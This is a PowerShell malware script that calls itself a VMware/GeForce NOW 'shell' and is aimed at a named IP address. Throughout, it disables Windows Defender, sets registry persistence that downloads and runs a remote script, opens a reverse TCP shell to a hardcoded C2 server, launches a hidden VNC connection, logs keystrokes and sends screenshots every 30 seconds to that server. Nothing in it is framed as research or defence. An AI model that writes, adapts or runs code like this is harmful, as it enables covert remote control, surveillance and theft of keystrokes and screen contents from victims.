# VMware Workstation Pro 17.6.3 - GeForce NOW Shell
# Auto-generated reverse shell for 80.250.98.90

Write-Host "[+] VMware GeForce NOW shell initializing..." -ForegroundColor Green

# ========================================
# CONFIG - YOUR C2 SERVER
# ========================================
$C2_HOST = "185.136.71.90"
$TCP_PORT = 4444
$VNC_PORT = "5900"

# ========================================
# ANTI-VIRUS EVASION + PERSISTENCE
# ========================================
# Disable Windows Defender (silent)
Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue

# Persistence via registry
$regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
Set-ItemProperty $regPath -Name "VMwareUpdate" -Value "powershell -w h -ep b -c IEX((New-Object Net.WebClient).DownloadString('http://$C2_HOST/shell.ps1'))"

# ========================================
# REVERSE TCP SHELL (Meterpreter-style)
# ========================================
function Invoke-ReverseShell {
    try {
        $client = New-Object System.Net.Sockets.TCPClient($C2_HOST, $TCP_PORT)
        $stream = $client.GetStream()
        [byte[]]$bytes = 0..65535|%{0}
        
        Write-Host "[+] TCP Shell connected to $C2_HOST`:$TCP_PORT" -ForegroundColor Green
        
        # Send system info
        $sysInfo = @"
Windows: $([System.Environment]::OSVersion.VersionString)
User: $env:USERNAME@$env:COMPUTERNAME
Arch: $([System.Runtime.InteropServices.RuntimeInformation]::OSArchitecture)
Path: $env:PATH
"@
        $sysInfoBytes = [System.Text.Encoding]::ASCII.GetBytes("SYSINFO:`n$sysInfo`n`n")
        $stream.Write($sysInfoBytes, 0, $sysInfoBytes.Length)
        
        while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
            $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i)
            $cmdOutput = Invoke-Expression $data 2>&1 | Out-String
            $cmdBytes = [System.Text.Encoding]::ASCII.GetBytes($cmdOutput + "PS> ")
            $stream.Write($cmdBytes, 0, $cmdBytes.Length)
        }
        $client.Close()
    }
    catch {
        Write-Host "[-] Connection failed: $($_.Exception.Message)" -ForegroundColor Red
        Start-Sleep 5
        Invoke-ReverseShell  # Retry
    }
}

# ========================================
# VNC LAUNCHER + SCREEN CAPTURE
# ========================================
function Start-VNC {
    Write-Host "[+] Launching VNC to $C2_HOST`:$VNC_PORT" -ForegroundColor Cyan
    
    # Try multiple VNC clients
    $vncClients = @(
        "vncviewer.exe",
        "vncviewer",
        "${env:ProgramFiles}\RealVNC\VNC Viewer\vncviewer.exe"
    )
    
    foreach ($client in $vncClients) {
        if (Test-Path $client) {
            Start-Process $client -ArgumentList "$C2_HOST`:$VNC_PORT" -WindowStyle Hidden
            return
        }
    }
    
    # Fallback: Download VNC viewer
    Invoke-WebRequest -Uri "http://$C2_HOST/vncviewer.exe" -OutFile "$env:TEMP\vnc.exe"
    Start-Process "$env:TEMP\vnc.exe" -ArgumentList "$C2_HOST`:$VNC_PORT" -WindowStyle Hidden
}

# ========================================
# KEYLOGGER + SCREENSHOT BEACON
# ========================================
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

function Start-Keylogger {
    $logFile = "$env:TEMP\vmware.log"
    while($true) {
        try {
            Add-Type -TypeDefinition @"
                using System;
                using System.Runtime.InteropServices;
                public class KeyLogger {
                    [DllImport("user32.dll")]
                    public static extern int GetAsyncKeyState(Int32 i);
                    [DllImport("user32.dll")]
                    public static extern Int32 GetKeyboardState(Byte[] pbKeyState);
                }
"@
            $keys = @{}
            0x30..0x5A | % { 
                if ([KeyLogger]::GetAsyncKeyState($_) -band 0x8000) { 
                    $keys[$_] = [char]$_
                }
            }
            if ($keys.Count -gt 0) {
                $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
                "$timestamp : $($keys.Values -join '')" | Out-File $logFile -Append
                # Beacon keys to C2
                $keyData = (Get-Content $logFile -Raw) -replace "`n|`r", " "
                $webClient = New-Object Net.WebClient
                $webClient.Headers.Add("Content-Type", "application/x-www-form-urlencoded")
                $webClient.UploadString("http://$C2_HOST/log.php", "data=$([System.Web.HttpUtility]::UrlEncode($keyData))")
            }
        }
        catch {}
        Start-Sleep 0.1
    }
}

function Take-Screenshot {
    $bmp = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height)
    $graphics = [System.Drawing.Graphics]::FromImage($bmp)
    $graphics.CopyFromScreen(0, 0, 0, 0, $bmp.Size)
    $bmp.Save("$env:TEMP\screen.png", [System.Drawing.Imaging.ImageFormat]::Png)
    $graphics.Dispose()
    $bmp.Dispose()
    
    # Upload to C2
    $webClient = New-Object Net.WebClient
    $webClient.UploadFile("http://$C2_HOST/screen.php", "$env:TEMP\screen.png")
}

# ========================================
# MAIN EXECUTION
# ========================================
Write-Host "[*] Starting VMware shell components..." -ForegroundColor Yellow

# Threaded execution (non-blocking)
Start-Job -ScriptBlock { Invoke-ReverseShell } | Out-Null
Start-Job -ScriptBlock { Start-VNC } | Out-Null
Start-Job -ScriptBlock { Start-Keylogger } | Out-Null

# Screenshot beacon every 30s
while($true) {
    Take-Screenshot
    Write-Host "[*] Screenshot beacon sent" -ForegroundColor Cyan
    Start-Sleep 30
}

Write-Host "[+] All VMware components active!" -ForegroundColor Green
Write-Host "[*] TCP: $C2_HOST`:$TCP_PORT" -ForegroundColor Green
Write-Host "[*] VNC: $C2_HOST`:$VNC_PORT" -ForegroundColor Green
Write-Host "[*] Logs: $env:TEMP\vmware.log" -ForegroundColor Green

# Keep alive
while($true) { Start-Sleep 60 }
